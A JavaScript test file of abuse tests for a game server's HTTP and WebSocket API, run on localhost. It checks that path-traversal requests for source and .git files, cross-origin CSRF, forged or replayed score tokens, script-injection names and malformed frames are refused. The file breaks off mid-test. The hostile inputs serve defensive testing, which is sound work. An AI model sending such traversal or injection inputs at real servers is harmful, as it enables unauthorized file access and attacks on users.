// Phase 7 server security abuse tests. Local only: ephemeral ports,
// temp data dirs, no network beyond 127.0.0.1.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import http from 'node:http';
import crypto from 'node:crypto';
import { createRequire } from 'node:module';

const require = createRequire(import.meta.url);
const { createElahServer, envConfig, REQUIRED_SHELL_FILES } = require('../server.js');
const bundleExclusions = require('../scripts/bundle_exclusions.js');
const { LeaderboardStore, retainScores, MAX_NONCES } = require('../server/store.js');
const { InstanceLock, STALE_MS } = require('../server/instance_lock.js');

const SECRET = 'test-secret-that-is-at-least-32-chars-long';

// Minimal QA-stripped public bundle fixture: the server must serve this
// (not the repo source) unless dev-source is explicitly opted into.
function makeBundle(t, { qaStripped = true, gameJs = "const Q = (() => { const raw = new URLSearchParams(location.search); return raw; })(); for (const k of ['q','challenge','nomusic','intro']) {} const BOT = false; const QA_SPEED = 1; const BOT_MENU = false; const QA_RENDER = 1; const HD = 0; const LQ = null, LQO = null; const SHOT_X = 1; // stripped\n", omit = null, extraFiles = {} } = {}) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'elah-bundle-'));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  const files = {
    'index.html': '<!doctype html><meta http-equiv="Content-Security-Policy" content="default-src \'self\'; script-src \'self\' \'sha256-ysRZfogXlxawiIWfKBuUvk70uo71lbSjpW3k4AQhWl8=\'; style-src \'self\' \'unsafe-inline\'; img-src \'self\' data: blob:; media-src \'self\' blob:; font-src \'self\' data:; connect-src \'self\' blob:; worker-src \'self\'; object-src \'none\'; base-uri \'none\'; form-action \'self\'; frame-src \'none\'"><title>ELAH fixture</title>',
    'js/game.js': gameJs,
    'js/features.js': 'const params = new URLSearchParams(); const devOnline = false; export const FEATURES = Object.freeze({online: devOnline, multiplayer: devOnline, leaderboard: devOnline, proceduralArena: false, realismPreview: false,}); // stripped\n',
    'credits.html': '<!doctype html><meta http-equiv="Content-Security-Policy" content="default-src \'self\'; script-src \'self\' \'sha256-ysRZfogXlxawiIWfKBuUvk70uo71lbSjpW3k4AQhWl8=\'; style-src \'self\' \'unsafe-inline\'; img-src \'self\' data: blob:; media-src \'self\' blob:; font-src \'self\' data:; connect-src \'self\' blob:; worker-src \'self\'; object-src \'none\'; base-uri \'none\'; form-action \'self\'; frame-src \'none\'"><title>credits</title>',
    'sw.js': 'const CACHE_BASE = "elah-__ELAH_CACHE_HASH__-fixture";\nconst PRECACHE = [' + REQUIRED_SHELL_FILES.filter(r => r !== 'og.jpg' && r !== 'sw.js').map(r => `'./${r}'`).join(',') + '];\nconst PRECACHE_OPTIONAL = [];\n', // §96 fixture precache covers the required shell like the shipped worker
  };
  // Full required shell (parity with build_web --check): placeholders
  // for every shell file not given specific fixture content above.
  for (const rel of REQUIRED_SHELL_FILES) {
    if (!(rel in files)) files[rel] = rel.endsWith('.js') ? '// fixture shell\n' : rel.endsWith('.webmanifest') ? JSON.stringify({ start_url: './index.html', scope: './', icons: [] }) : rel.endsWith('.css') ? '.fixture{color:#fff}' : 'fixture-shell-bytes'; /* §81 valid manifest/CSS fixture */
  }
  Object.assign(files, extraFiles);
  if (omit) delete files[omit];
  for (const [rel, body] of Object.entries(files)) {
    fs.mkdirSync(path.dirname(path.join(dir, rel)), { recursive: true });
    fs.writeFileSync(path.join(dir, rel), body);
  }
  try { require('../scripts/sw_cache.js').stampSwCache(dir); files['sw.js'] = fs.readFileSync(path.join(dir,'sw.js'),'utf8'); } catch {}
  const manifest = {
    name: 'elah-warrior', version: '0.0.0-fixture', realismIncluded: false, qaStripped,
    cacheHash: ((files['sw.js'] || '').match(/elah-([a-f0-9]{12})-/) || [])[1] || '000000000000', // §99 mandatory manifest identity
    totalBytes: Object.values(files).reduce((n,b)=>n+Buffer.byteLength(b),0),
    files: Object.entries(files).map(([rel, body]) => ({
      path: rel, bytes: Buffer.byteLength(body),
      sha256: crypto.createHash('sha256').update(body).digest('hex'),
    })),
  };
  fs.writeFileSync(path.join(dir, 'build-manifest.json'), JSON.stringify(manifest));
  return dir;
}

async function startApp(t, config = {}, nowRef = { t: Date.now() }) {
  const dataDir = fs.mkdtempSync(path.join(os.tmpdir(), 'elah-phase7-'));
  const app = createElahServer({
    config: { online: true, singleInstance: true, secret: SECRET, secretOk: true, dataDir, allowedOrigins: [], trustProxy: false, staticDir: makeBundle(t), ...config },
    now: () => nowRef.t,
    log: { log() {}, error() {}, warn() {} },
  });
  await new Promise(resolve => app.server.listen(0, '127.0.0.1', resolve));
  const port = app.server.address().port;
  t.after(async () => {
    await app.shutdown();
    fs.rmSync(dataDir, { recursive: true, force: true });
  });
  return { app, port, base: `http://127.0.0.1:${port}`, origin: `http://127.0.0.1:${port}`, dataDir, nowRef };
}

async function api(ctx, method, pathname, { body, cookie, origin = ctx.origin, headers = {} } = {}) {
  const res = await fetch(ctx.base + pathname, {
    method,
    headers: {
      ...(body !== undefined ? { 'Content-Type': 'application/json' } : {}),
      ...(origin ? { Origin: origin } : {}),
      'X-ELAH-Client': '1',
      ...(cookie ? { Cookie: cookie } : {}),
      ...headers,
    },
    body: body !== undefined ? (typeof body === 'string' ? body : JSON.stringify(body)) : undefined,
  });
  const text = await res.text();
  let json = null;
  try { json = JSON.parse(text); } catch { /* plain */ }
  return { res, json, text, setCookie: res.headers.get('set-cookie') };
}
async function guestCookie(ctx) {
  const r = await api(ctx, 'POST', '/api/session', { body: {} });
  assert.equal(r.res.status, 200);
  assert.match(r.setCookie, /elah_session=/);
  assert.match(r.setCookie, /HttpOnly/);
  assert.match(r.setCookie, /SameSite=Lax/);
  return r.setCookie.split(';')[0];
}
function rawGet(ctx, rawPath) {
  return new Promise((resolve, reject) => {
    const req = http.request({ host: '127.0.0.1', port: ctx.port, path: rawPath, method: 'GET' }, res => {
      let data = '';
      res.on('data', c => { data += c; });
      res.on('end', () => resolve({ status: res.statusCode, headers: res.headers, body: data }));
    });
    req.on('error', reject);
    req.end();
  });
}

// Minimal masked WebSocket client for abuse tests.
function wsConnect(ctx, { cookie, origin = ctx.origin } = {}) {
  return new Promise((resolve, reject) => {
    const key = crypto.randomBytes(16).toString('base64');
    const req = http.request({
      host: '127.0.0.1', port: ctx.port, path: '/ws', method: 'GET',
      headers: {
        Connection: 'Upgrade', Upgrade: 'websocket',
        'Sec-WebSocket-Key': key, 'Sec-WebSocket-Version': '13',
        ...(origin ? { Origin: origin } : {}),
        ...(cookie ? { Cookie: cookie } : {}),
      },
    });
    req.on('upgrade', (res, socket) => resolve(new WsClient(socket)));
    req.on('response', res => { res.resume(); reject(Object.assign(new Error('upgrade rejected'), { status: res.statusCode })); });
    req.on('error', reject);
    req.end();
  });
}
class WsClient {
  constructor(socket) {
    this.socket = socket;
    this.buffer = Buffer.alloc(0);
    this.messages = [];
    this.waiters = [];
    this.closed = false;
    socket.on('data', chunk => this._data(chunk));
    socket.on('close', () => { this.closed = true; this._wake(); });
    socket.on('error', () => { this.closed = true; this._wake(); });
  }
  _data(chunk) {
    this.buffer = Buffer.concat([this.buffer, chunk]);
    while (this.buffer.length >= 2) {
      const opcode = this.buffer[0] & 0x0f;
      let len = this.buffer[1] & 0x7f;
      let offset = 2;
      if (len === 126) { if (this.buffer.length < 4) return; len = this.buffer.readUInt16BE(2); offset = 4; }
      else if (len === 127) { if (this.buffer.length < 10) return; len = Number(this.buffer.readBigUInt64BE(2)); offset = 10; }
      if (this.buffer.length < offset + len) return;
      const payload = this.buffer.subarray(offset, offset + len);
      this.buffer = this.buffer.subarray(offset + len);
      if (opcode === 1) {
        try { this.messages.push(JSON.parse(payload.toString('utf8'))); } catch { /* ignore */ }
      } else if (opcode === 8) {
        this.closed = true;
      } else if (opcode === 9) {
        this._sendFrame(10, payload);
      }
      this._wake();
    }
  }
  _wake() {
    const waiters = this.waiters.splice(0);
    for (const w of waiters) w();
  }
  _sendFrame(opcode, payload, { masked = true, fin = true } = {}) {
    const data = Buffer.isBuffer(payload) ? payload : Buffer.from(String(payload));
    const mask = crypto.randomBytes(4);
    let header;
    if (data.length < 126) { header = Buffer.alloc(2); header[1] = data.length; }
    else if (data.length < 65536) { header = Buffer.alloc(4); header[1] = 126; header.writeUInt16BE(data.length, 2); }
    else { header = Buffer.alloc(10); header[1] = 127; header.writeBigUInt64BE(BigInt(data.length), 2); }
    header[0] = (fin ? 0x80 : 0) | opcode;
    if (!masked) { this.socket.write(Buffer.concat([header, data])); return; }
    header[1] |= 0x80;
    const maskedData = Buffer.from(data);
    for (let i = 0; i < maskedData.length; i++) maskedData[i] ^= mask[i % 4];
    this.socket.write(Buffer.concat([header, mask, maskedData]));
  }
  send(obj) { this._sendFrame(1, JSON.stringify(obj)); }
  async waitFor(pred, timeoutMs = 3000) {
    const deadline = Date.now() + timeoutMs;
    for (;;) {
      const idx = this.messages.findIndex(pred);
      if (idx >= 0) return this.messages.splice(idx, 1)[0];
      if (this.closed) throw new Error('socket closed while waiting');
      if (Date.now() > deadline) throw new Error('timed out waiting for WS message');
      await new Promise(r => { this.waiters.push(r); setTimeout(r, 50); });
    }
  }
  async waitClosed(timeoutMs = 3000) {
    const deadline = Date.now() + timeoutMs;
    while (!this.closed && Date.now() < deadline) await new Promise(r => setTimeout(r, 25));
    return this.closed;
  }
  destroy() { this.socket.destroy(); }
}

test('disabled online and missing secret fail closed; health and static still work', async t => {
  const off = await startApp(t, { online: false });
  assert.equal((await api(off, 'GET', '/api/leaderboard')).res.status, 503);
  assert.equal((await api(off, 'POST', '/api/session', { body: {} })).res.status, 503);
  // Erase-all cookie clearing works with online disabled (§50), but
  // origin/custom-header checks still apply and nothing else opens.
  const del = await api(off, 'DELETE', '/api/session', { cookie: 'elah_session=stale' });
  assert.equal(del.res.status, 200);
  assert.match(del.setCookie, /elah_session=;.*Max-Age=0/);
  assert.equal((await api(off, 'DELETE', '/api/session', { origin: 'https://evil.example' })).res.status, 403);
  assert.equal((await api(off, 'DELETE', '/api/session', { headers: { 'X-ELAH-Client': '' } })).res.status, 403);
  // §53 custom domain, no public origin configured: same-origin erase
  // clears the cookie (Secure on https); cross-origin still refused.
  const rawDelete = origin => new Promise((resolve, reject) => {
    const req = http.request({ host: '127.0.0.1', port: off.port, path: '/api/session', method: 'DELETE',
      headers: { Host: 'elah.example', Origin: origin, 'X-ELAH-Client': '1' } }, res => {
      res.resume(); res.on('end', () => resolve({ status: res.statusCode, setCookie: res.headers['set-cookie']?.join(';') || '' }));
    });
    req.on('error', reject); req.end();
  });
  const custom = await rawDelete('https://elah.example');
  assert.equal(custom.status, 200);
  assert.match(custom.setCookie, /elah_session=;.*Max-Age=0/);
  assert.match(custom.setCookie, /Secure/);
  assert.equal((await rawDelete('https://evil.example')).status, 403);
  await assert.rejects(wsConnect(off, {}), e => e.status === 503);
  const health = await api(off, 'GET', '/healthz');
  assert.deepEqual(health.json, { ok: true, online: false });

  const noSecret = await startApp(t, { secret: 'short', secretOk: false });
  assert.equal((await api(noSecret, 'POST', '/api/session', { body: {} })).res.status, 503);
  assert.equal((await api(noSecret, 'GET', '/api/leaderboard')).res.status, 503);
});

test('static allowlist blocks traversal, source, data and dotfiles; headers present', async t => {
  const ctx = await startApp(t);
  for (const p of ['/server.js', '/package.json', '/docs/STATUS.md', '/scripts/verify_boot.js',
    '/tests/server_security.test.mjs', '/.git/config', '/.elah-data/leaderboard.json',
    '/../server.js', '/%2e%2e%2fserver.js', '/js/../../server.js', '/assets/../server.js',
    '/server/security.js', '/scores.json', '/rooms_state.json']) {
    const r = await rawGet(ctx, p);
    assert.equal(r.status, 404, `${p} should 404, got ${r.status}`);
    assert.ok(!r.body.includes('ELAH_HMAC_SECRET'), p);
  }
  const home = await rawGet(ctx, '/');
  assert.equal(home.status, 200);
  assert.match(home.headers['content-security-policy'], /default-src 'self'/);
  assert.equal(home.headers['x-content-type-options'], 'nosniff');
  assert.equal(home.headers['x-frame-options'], 'DENY');
  assert.equal(home.headers['access-control-allow-origin'], undefined);
  const js = await rawGet(ctx, '/js/features.js');
  assert.equal(js.status, 200);
});

test('session, run token and score: honest accepted once, forged/replayed/implausible rejected', async t => {
  const nowRef = { t: Date.now() };
  const ctx = await startApp(t, {}, nowRef);
  // No session -> no run, no score.
  assert.equal((await api(ctx, 'POST', '/api/runs', { body: { level: 1 } })).res.status, 401);
  const cookie = await guestCookie(ctx);
  // CSRF guards.
  assert.equal((await api(ctx, 'POST', '/api/runs', { body: { level: 1 }, cookie, origin: 'https://evil.example' })).res.status, 403);
  const noHeader = await fetch(ctx.base + '/api/runs', {
    method: 'POST', headers: { 'Content-Type': 'application/json', Origin: ctx.origin, Cookie: cookie },
    body: JSON.stringify({ level: 1 }),
  });
  assert.equal(noHeader.status, 403);
  // Invalid level / extra fields.
  assert.equal((await api(ctx, 'POST', '/api/runs', { body: { level: 99 }, cookie })).res.status, 400);
  assert.equal((await api(ctx, 'POST', '/api/runs', { body: { level: 1, admin: true }, cookie })).res.status, 400);

  const run = await api(ctx, 'POST', '/api/runs', { body: { level: 1 }, cookie });
  assert.equal(run.res.status, 201);
  const token = run.json.token;
  const score = { name: 'Delight', hero: 'david', level: 1, kills: 18, time: 60, token };
  // Too soon: server-observed age below minimum.
  assert.equal((await api(ctx, 'POST', '/api/score', { body: score, cookie })).res.status, 403);
  nowRef.t += 65_000;
  // Forged signature.
  const forged = token.slice(0, -2) + (token.endsWith('aa') ? 'bb' : 'aa');
  assert.equal((await api(ctx, 'POST', '/api/score', { body: { ...score, token: forged }, cookie })).res.status, 403);
  // Another guest session cannot spend this run.
  const otherCookie = await guestCookie(ctx);
  assert.equal((await api(ctx, 'POST', '/api/score', { body: score, cookie: otherCookie })).res.status, 403);
  // XSS name and implausible kills rejected without consuming the token.
  assert.equal((await api(ctx, 'POST', '/api/score', { body: { ...score, name: '<script>x</script>' }, cookie })).res.status, 400);
  assert.equal((await api(ctx, 'POST', '/api/score', { body: { ...score, kills: 999 }, cookie })).res.status, 403);
  assert.equal((await api(ctx, 'POST', '/api/score', { body: { ...score, hero: 'admin' }, cookie })).res.status, 400);
  // Honest submission accepted, then replay rejected.
  const ok = await api(ctx, 'POST', '/api/score', { body: score, cookie });
  assert.equal(ok.res.status, 201);
  assert.equal(ok.json.rank, 1);
  assert.equal((await api(ctx, 'POST', '/api/score', { body: score, cookie })).res.status, 409);
  const board = await api(ctx, 'GET', '/api/leaderboard');
  assert.equal(board.res.status, 200);
  assert.equal(board.json.scores.length, 1);
  assert.equal(board.json.scores[0].name, 'Delight');
  assert.ok(!('sid' in board.json.scores[0]) && !('id' in board.json.scores[0]));
  // Data file exists outside the web root and is not served.
  assert.ok(fs.existsSync(path.join(ctx.dataDir, 'leaderboard.json')));
  assert.equal((await rawGet(ctx, '/leaderboard.json')).status, 404);
});

test('oversized body, wrong content type and rate limit fail safely', async t => {
  const ctx = await startApp(t);
  const cookie = await guestCookie(ctx);
  const big = await api(ctx, 'POST', '/api/score', { body: 'x'.repeat(9000), cookie });
  assert.equal(big.res.status, 413);
  // Chunked oversize (no Content-Length to pre-reject): the streaming cap
  // fires mid-body; the server must answer 413 and stay responsive while
  // the rest of the body drains, without buffering it.
  const chunkedStatus = await new Promise((resolve, reject) => {
    const req = http.request(ctx.base + '/api/score', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json', Origin: ctx.origin, 'X-ELAH-Client': '1', Cookie: cookie },
    }, res => { res.resume(); res.on('end', () => resolve(res.statusCode)); });
    req.on('error', reject);
    for (let i = 0; i < 64; i++) req.write('x'.repeat(4096)); // 256 KiB, no declared length
    req.end();
  });
  assert.equal(chunkedStatus, 413);
  assert.equal((await api(ctx, 'GET', '/api/leaderboard')).res.status, 200, 'server responsive after oversize drain');
  const wrongType = await fetch(ctx.base + '/api/runs', {
    method: 'POST',
    headers: { 'Content-Type': 'text/plain', Origin: ctx.origin, 'X-ELAH-Client': '1', Cookie: cookie },
    body: 'level=1',
  });
  assert.equal(wrongType.status, 415);
  let last = null;
  for (let i = 0; i < 35; i++) last = await api(ctx, 'POST', '/api/session', { body: {} });
  assert.equal(last.res.status, 429);
  assert.ok(last.res.headers.get('retry-after'));
});

test('websocket requires origin + session; relay is allowlisted and names are server-stamped', async t => {
  const ctx = await startApp(t);
  await assert.rejects(wsConnect(ctx, {}), e => e.status === 401);
  const cookieA = await guestCookie(ctx);
  await assert.rejects(wsConnect(ctx, { cookie: cookieA, origin: 'https://evil.example' }), e => e.status === 403);

  const a = await wsConnect(ctx, { cookie: cookieA });
  const cookieB = await guestCookie(ctx);
  const b = await wsConnect(ctx, { cookie: cookieB });
  t.after(() => { a.destroy(); b.destroy(); });

  a.send({ type: 'create_room', name: '<b>Evil</b>', mode: 'coop', level: 1, hero: 'david', visibility: 'public' });
  const badName = await a.waitFor(m => m.type === 'error');
  assert.ok(badName);
  a.send({ type: 'create_room', name: 'Alice', mode: 'coop', level: 1, hero: 'david', visibility: 'public' });
  const joined = await a.waitFor(m => m.type === 'room_joined');
  assert.match(joined.room.code, /^[A-Z2-9]{8}$/);
  b.send({ type: 'join_room', code: joined.room.code, name: 'Bob', hero: 'benaiah' });
  await b.waitFor(m => m.type === 'room_joined');
  await a.waitFor(m => m.type === 'player_joined');

  // Forged server-only events are rejected, never relayed.
  a.send({ type: 'coop_victory', kills: 999 });
  await a.waitFor(m => m.type === 'error');
  a.send({ type: 'server_wave_spawn', enemies: [] });
  await a.waitFor(m => m.type === 'error');
  assert.ok(!b.messages.some(m => m.type === 'coop_victory' || m.type === 'server_wave_spawn'));

  // Chat with a spoofed name field is rejected outright (strict schema);
  // a clean chat is stamped with the server-side player name.
  a.send({ type: 'chat', text: 'hi', name: 'Mallory' });
  await a.waitFor(m => m.type === 'error');
  a.send({ type: 'chat', text: 'hello <script>alert(1)</script>' });
  const chat = await b.waitFor(m => m.type === 'chat');
  assert.equal(chat.name, 'Alice');
  assert.equal(chat.text, 'hello <script>alert(1)</script>'); // data; client renders via textContent

  b.send({ type: 'update_lobby', ready: true });
  await a.waitFor(m => m.type === 'lobby_updated');
  // Oversized damage / invalid state rejected.
  a.send({ type: 'start_game' });
  await b.waitFor(m => m.type === 'game_started');
  a.send({ type: 'hit_enemy', enemyIdx: 0, dmg: -500, dir: [0, 0, 1] });
  await a.waitFor(m => m.type === 'error');
  // Join after start rejected.
  const cookieC = await guestCookie(ctx);
  const c = await wsConnect(ctx, { cookie: cookieC });
  t.after(() => c.destroy());
  c.send({ type: 'join_room', code: joined.room.code, name: 'Carol', hero: 'jael' });
  await c.waitFor(m => m.type === 'error');
  // Leave works.
  b.send({ type: 'leave_room' });
  await b.waitFor(m => m.type === 'room_left');
});

test('websocket frame abuse: unmasked and oversized frames close the socket', async t => {
  const ctx = await startApp(t);
  const cookie = await guestCookie(ctx);
  const unmasked = await wsConnect(ctx, { cookie });
  unmasked._sendFrame(1, JSON.stringify({ type: 'list_rooms' }), { masked: false });
  assert.equal(await unmasked.waitClosed(), true);

  const big = await wsConnect(ctx, { cookie });
  big._sendFrame(1, 'x'.repeat(20000));
  assert.equal(await big.waitClosed(), true);
});

test('store: atomic persist, backup fallback, corrupt fails closed', async t => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'elah-store-'));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  const store = new LeaderboardStore(dir);
  assert.equal(store.healthy, true);
  const nonceHash = require('node:crypto').createHash('sha256').update('abc').digest('hex'); // §105 restored nonces are live-shaped hex
  assert.equal(store.consumeNonce(nonceHash, Date.now() + 60000, Date.now()), true);
  assert.equal(store.consumeNonce(nonceHash, Date.now() + 60000, Date.now()), false);
  const rank = store.addScore({ id: 'x1', name: 'A', hero: 'david', level: 1, kills: 5, time: 60, verified: true, date: '2026-12-22' });
  assert.equal(rank, 1);
  // Corrupt main, backup from previous persist still loads.
  fs.writeFileSync(path.join(dir, 'leaderboard.json'), '{corrupt');
  const recovered = new LeaderboardStore(dir);
  assert.equal(recovered.healthy, true);
  // Main deleted entirely: backup still recovers (not a silent reset),
  // and the next persist must not copy a corrupt/missing main over it.
  fs.rmSync(path.join(dir, 'leaderboard.json'));
  const recovered2 = new LeaderboardStore(dir);
  assert.equal(recovered2.healthy, true);
  assert.ok(recovered2.data.usedNonces[nonceHash], 'backup state recovered when main is missing');
  const bakBefore = fs.readFileSync(path.join(dir, 'leaderboard.json.bak'), 'utf8');
  recovered2.addScore({ id: 'x2', name: 'B', hero: 'david', level: 1, kills: 6, time: 60, verified: true, date: '2026-12-22' });
  assert.equal(fs.readFileSync(path.join(dir, 'leaderboard.json.bak'), 'utf8'), bakBefore, 'good backup preserved on first persist after recovery');
  assert.ok(!fs.readdirSync(dir).some(f => f.includes('.tmp-')), 'no temp files leaked');
  // Corrupt both: fail closed, never silently reset.
  fs.writeFileSync(path.join(dir, 'leaderboard.json'), '{corrupt');
  fs.writeFileSync(path.join(dir, 'leaderboard.json.bak'), '{corrupt');
  const dead = new LeaderboardStore(dir);
  assert.equal(dead.healthy, false);
  assert.throws(() => dead.listScores({}));
});

test('public static serves stripped bundle only; dev source needs explicit opt-in', async t => {
  // Default public mode (fixture bundle): stripped files, no source, no dev pages
  // even if the dev-surface flags are set without dev-source.
  const pub = await startApp(t, { realismDev: true, devArena: true, moderationAdmin: true });
  assert.equal(pub.app.staticReady, true);
  const game = await rawGet(pub, '/js/game.js');
  assert.equal(game.status, 200);
  assert.match(game.body, /const BOT = false/);
  assert.ok(!game.body.includes('window.__elah'));
  for (const p of ['/realism.html', '/dev-arena.html', '/moderation-dev.html', '/js/realism.js']) {
    assert.equal((await rawGet(pub, p)).status, 404, p);
  }
  // Explicit dev-source serves the repo tree (QA hook present) — local only.
  const dev = await startApp(t, { staticDir: '', devSource: true });
  assert.equal(dev.app.staticReady, true);
  const srcGame = await rawGet(dev, '/js/game.js');
  assert.equal(srcGame.status, 200);
  assert.ok(srcGame.body.includes('window.__elah'), 'dev source keeps QA hook for browser tests');
  // Env parsing: only the exact opt-in enables source serving.
  assert.equal(envConfig({}).devSource, false);
  assert.equal(envConfig({ ELAH_DEV_SOURCE: '1' }).devSource, true);
  assert.equal(envConfig({ ELAH_DEV_SOURCE: 'true' }).devSource, false);
});

test('missing or unstripped public bundle fails closed, never falls back to source', async t => {
  const missing = await startApp(t, { staticDir: path.join(os.tmpdir(), 'elah-no-such-bundle-xyz') });
  assert.equal(missing.app.staticReady, false);
  assert.equal((await api(missing, 'POST', '/api/session', { body: {} })).res.status, 503, 'unverified bundle closes the HTTP API too');
  assert.equal((await api(missing, 'GET', '/api/leaderboard')).res.status, 503);
  assert.equal((await rawGet(missing, '/')).status, 503);
  assert.equal((await rawGet(missing, '/js/game.js')).status, 503);
  const health = await rawGet(missing, '/healthz');
  assert.equal(health.status, 503);
  assert.deepEqual(JSON.parse(health.body), { ok: false, online: false }); // unverified bundle closes online too

  // A bundle whose manifest admits QA gates were retained (--dev-qa build).
  const devQa = await startApp(t, { staticDir: makeBundle(t, { qaStripped: false }) });
  assert.equal(devQa.app.staticReady, false);
  assert.equal((await rawGet(devQa, '/js/game.js')).status, 503);

  // Manifest claims stripped but game.js is really source (hashes recomputed
  // to match): the forbidden-pattern belt-and-braces must still refuse.
  const forged = await startApp(t, { staticDir: makeBundle(t, { gameJs: "window.__elah = {};\n" }) });
  assert.equal(forged.app.staticReady, false);
  assert.equal((await rawGet(forged, '/js/game.js')).status, 503);

  // Default root (no staticDir/devSource) is dist-web, never the repo root.
  const dataDir = fs.mkdtempSync(path.join(os.tmpdir(), 'elah-default-root-'));
  t.after(() => fs.rmSync(dataDir, { recursive: true, force: true }));
  const app = createElahServer({ config: { dataDir }, log: { log() {}, error() {}, warn() {} } });
  assert.ok(app.staticRoot.endsWith(path.join('elah-warrior', 'dist-web')) || app.staticRoot.endsWith('dist-web'), app.staticRoot);
  await app.shutdown();
});

test('public bundle verification is exact: tamper, extra and symlink fail closed', async t => {
  const tamperedDir = makeBundle(t);
  fs.writeFileSync(path.join(tamperedDir, 'index.html'), '<title>tampered</title>');
  const tampered = await startApp(t, { staticDir: tamperedDir });
  assert.equal(tampered.app.staticReady, false);
  assert.equal((await rawGet(tampered, '/')).status, 503);

  const extraDir = makeBundle(t);
  fs.writeFileSync(path.join(extraDir, 'js/evil.js'), 'globalThis.evil=1');
  const extra = await startApp(t, { staticDir: extraDir });
  assert.equal(extra.app.staticReady, false);

  const linkDir = makeBundle(t);
  fs.rmSync(path.join(linkDir, 'sw.js'));
  fs.symlinkSync(path.join(linkDir, 'js/game.js'), path.join(linkDir, 'sw.js'));
  const linked = await startApp(t, { staticDir: linkDir });
  assert.equal(linked.app.staticReady, false, 'same-content symlink replacement must not pass');

  // §79 computed duplicate wins in JS but must fail bundle verification.
  const computed = await startApp(t, { staticDir: makeBundle(t, { extraFiles: {
    'js/features.js': "const params = new URLSearchParams(); const devOnline = false; export const FEATURES = Object.freeze({online: devOnline, ['online']: true, multiplayer: devOnline, leaderboard: devOnline, proceduralArena: false, realismPreview: false,});\n",
  } }) });
  assert.equal(computed.app.staticReady, false, 'computed FEATURES duplicate must not pass');
});

test('post-start static swap cannot change served bytes (verified snapshot)', async t => {
  const dir = makeBundle(t);
  const ctx = await startApp(t, { staticDir: dir });
  assert.equal(ctx.app.staticReady, true);
  const before = await rawGet(ctx, '/js/game.js');
  assert.equal(before.status, 200);
  assert.match(before.body, /const BOT = false/);
  const etag = before.headers.etag;
  assert.ok(etag);
  // Tamper, delete, symlink-swap and add files after startup.
  fs.writeFileSync(path.join(dir, 'js/game.js'), 'window.__elah = { evil: true };\n');
  fs.rmSync(path.join(dir, 'index.html'));
  fs.rmSync(path.join(dir, 'sw.js'));
  fs.symlinkSync('/etc/hostname', path.join(dir, 'sw.js'));
  fs.writeFileSync(path.join(dir, 'js/evil.js'), 'globalThis.evil=1');
  const after = await rawGet(ctx, '/js/game.js');
  assert.equal(after.status, 200);
  assert.equal(after.body, before.body, 'tampered file still serves verified bytes');
  assert.equal(after.headers.etag, etag);
  const index = await rawGet(ctx, '/');
  assert.equal(index.status, 200);
  assert.match(index.body, /ELAH fixture/, 'deleted index still serves from snapshot');
  assert.equal((await rawGet(ctx, '/js/evil.js')).status, 404, 'post-start extra file not served');
  const health = await rawGet(ctx, '/healthz');
  assert.equal(health.status, 200);
  // Range + conditional requests work against the snapshot.
  const ranged = await fetch(ctx.base + '/js/game.js', { headers: { Range: 'bytes=0-4' } });
  assert.equal(ranged.status, 206);
  assert.equal(await ranged.text(), before.body.slice(0, 5));
  const cond = await fetch(ctx.base + '/js/game.js', { headers: { 'If-None-Match': etag } });
  assert.equal(cond.status, 304);
  const head = await fetch(ctx.base + '/js/game.js', { method: 'HEAD' });
  assert.equal(head.status, 200);
  assert.equal(await head.text(), '');
});

test('dev static aliases cannot bypass provenance gates or crash on extension', async t => {
  const root = new URL('../', import.meta.url).pathname;
  const alias = path.join(root, 'assets/__elah_alias_test__.js');
  const note = path.join(root, 'assets/__elah_note_test__.js');
  for (const f of [alias, note]) fs.rmSync(f, { force: true });
  fs.symlinkSync(path.join(root, 'js/realism.js'), alias);
  fs.symlinkSync(path.join(root, 'audio/narration/narrator_script.txt'), note);
  t.after(() => { for (const f of [alias, note]) fs.rmSync(f, { force: true }); });
  const ctx = await startApp(t, { staticDir: '', devSource: true, realismDev: false });
  assert.equal((await rawGet(ctx, '/assets/__elah_alias_test__.js')).status, 404,
    'real path js/realism.js must re-run the provenance gate');
  assert.equal((await rawGet(ctx, '/assets/__elah_note_test__.js')).status, 404,
    'unknown real extension must 404, not crash on Content-Type');
  assert.equal((await rawGet(ctx, '/js/features.js')).status, 200, 'server stays up');
});

test('leaderboard covers all 36 chapters (Books II-III run token + score)', async t => {
  const nowRef = { t: Date.now() };
  const ctx = await startApp(t, {}, nowRef);
  const cookie = await guestCookie(ctx);
  assert.equal((await api(ctx, 'POST', '/api/runs', { body: { level: 37 }, cookie })).res.status, 400);
  const run = await api(ctx, 'POST', '/api/runs', { body: { level: 36 }, cookie });
  assert.equal(run.res.status, 201);
  nowRef.t += 65_000;
  // Client submits first token of chapter name ("New Jerusalem" -> "new").
  const ok = await api(ctx, 'POST', '/api/score', {
    body: { name: 'Delight', hero: 'new', level: 36, kills: 14, time: 60, token: run.json.token }, cookie });
  assert.equal(ok.res.status, 201);
  const board = await api(ctx, 'GET', '/api/leaderboard?level=36');
  assert.equal(board.res.status, 200); assert.equal(board.json.scores.length, 1);
  assert.equal((await api(ctx, 'GET', '/api/leaderboard?level=37')).res.status, 400);
  // Stephen (34) is non-combat: kill-heavy claims are implausible.
  const run34 = await api(ctx, 'POST', '/api/runs', { body: { level: 34 }, cookie });
  nowRef.t += 65_000;
  assert.equal((await api(ctx, 'POST', '/api/score', {
    body: { name: 'Delight', hero: 'stephen', level: 34, kills: 40, time: 60, token: run34.json.token }, cookie })).res.status, 403);
  assert.equal((await api(ctx, 'POST', '/api/score', {
    body: { name: 'Delight', hero: 'stephen', level: 34, kills: 0, time: 60, token: run34.json.token }, cookie })).res.status, 201);
});

test('store: per-chapter retention, duplicate-id idempotence, persist-failure rollback', t => {
  // 600 high-kill chapter-1 scores must not evict Stephen's 0-kill board.
  const rows = Array.from({ length: 600 }, (_, i) => ({ id: `c1-${i}`, level: 1, kills: 100, time: 60, date: '2026-12-23' }));
  rows.push({ id: 'stephen-1', level: 34, kills: 0, time: 55, date: '2026-12-23' });
  const kept = retainScores(rows);
  assert.equal(kept.filter(r => r.level === 1).length, 120, '§104 board 100 + backfill buffer 20');
  assert.ok(kept.some(r => r.id === 'stephen-1'));
  const speedRows = Array.from({ length: 150 }, (_, i) => ({ id: `slow-${i}`, level: 1, kills: 100, time: 600, date: '2026-12-23' }));
